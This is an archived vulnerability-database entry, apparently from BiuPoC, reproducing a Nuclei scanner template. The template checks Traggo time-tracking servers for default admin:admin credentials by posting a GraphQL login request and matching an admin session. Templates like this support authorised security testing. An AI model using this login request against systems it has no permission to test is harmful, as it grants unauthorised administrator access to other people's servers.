---
title: 'traggo-default-login: Traggo - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Traggo
published: '2025-12-02'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/traggo-default-login.yaml
biupoc_url: https://poc.biu.life/ti/tegm_wjfOmuj6eYLFCsM1e0O4IzG8w1GTaFkSFyb1Wdc66hpZecs7mMor0lXmz0UCLe9aesW04CJxg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/traggo-default-login.yaml
- https://traggo.net/first-login/
- https://traggo.net/config/
- https://traggo.net/install/
- https://github.com/traggo/server/issues/87
- https://wiki.opensourceisawesome.com/books/time-tracking/page/install-and-use-traggo-time-tracking
- https://lindevs.com/install-traggo-inside-docker-container-in-linux
- https://s4e.io/tools/traggo-default-login-scanner
---

# traggo-default-login: Traggo - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tegm_wjfOmuj6eYLFCsM1e0O4IzG8w1GTaFkSFyb1Wdc66hpZecs7mMor0lXmz0UCLe9aesW04CJxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Traggo
- **收录日期**：2025-12-02
- **PoC 状态**：Public

## 描述

Detected Traggo time tracking application was found using default admin credentials.

## PoC

```yaml
id: traggo-default-login

info:
  name: Traggo - Default Login
  author: 0x_Akoko
  severity: high
  description: |
    Detected Traggo time tracking application was found using default admin credentials.
  reference:
    - https://traggo.net/first-login/
  metadata:
    max-request: 1
    verified: true
  tags: traggo,default-login,time-tracking,vuln

variables:
  username: "admin"
  password: "admin"

http:
  - raw:
      - |
        POST /graphql HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"operationName":"Login","variables":{"name":"{{username}}","pass":"{{password}}","deviceType":"ShortExpiry"},"query":"mutation Login($name: String!, $pass: String!, $deviceType: DeviceType!) {\n  login(username: $name, pass: $pass, deviceName: \"web ui\", type: $deviceType, cookie: true) {\n    user {\n      id\n      name\n      admin\n      __typename\n    }\n    __typename\n  }\n}\n"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(set_cookie, "traggo=")'
          - 'contains_all(body, "name\":\"admin", "admin\":true")'
        condition: and
# digest: 4b0a00483046022100a7cca5fa8455a264b22479840ac321208d205649a2bfb84a6dad9846c34d7c7a022100ead680475cb06614eb26c65f52ca90362068ff805021563564ce810002355d62:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_traggo-default-login-traggo-default-login.yaml`](../../pocs/2025/2025_traggo-default-login-traggo-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/traggo-default-login.yaml
- https://traggo.net/first-login/
- https://traggo.net/config/
- https://traggo.net/install/
- https://github.com/traggo/server/issues/87
- https://wiki.opensourceisawesome.com/books/time-tracking/page/install-and-use-traggo-time-tracking
- https://lindevs.com/install-traggo-inside-docker-container-in-linux
- https://s4e.io/tools/traggo-default-login-scanner
